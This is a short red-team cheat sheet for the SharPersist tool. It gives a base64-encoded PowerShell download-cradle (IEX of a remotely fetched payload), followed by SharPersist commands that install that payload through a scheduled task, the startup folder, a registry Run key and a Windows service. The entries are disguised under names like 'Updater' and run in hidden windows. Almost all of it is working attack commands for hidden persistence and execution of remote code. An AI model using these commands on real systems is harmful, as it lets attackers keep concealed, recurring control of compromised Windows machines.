https://github.com/mandiant/SharPersist


* Create base-64 encoded payload to use for persistence 

```
$str = 'IEX ((new-object net.webclient).downloadstring("<Payload on host>"))'
[System.Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($str))
```

# Windows task scheduler

```
SharPersist.exe -t schtask -c "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -a "-nop -w hidden -enc <base64 payload> " -n "Updater" -m add -o hourly
```

# Startup folder

```
SharPersist.exe -t startupfolder -c "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -a "-nop -w hidden -enc <payload>" -f "UserEnvSetup" -m add
```


# Registry AutoRun



```
SharPersist.exe -t reg -c "C:\ProgramData\<payload>.exe" -a "/q /n" -k "hkcurun" -v "Updater" -m add 
```

# Service

```
SharPersist.exe -t service -c "<path to payload>" -n <service name> -m add
```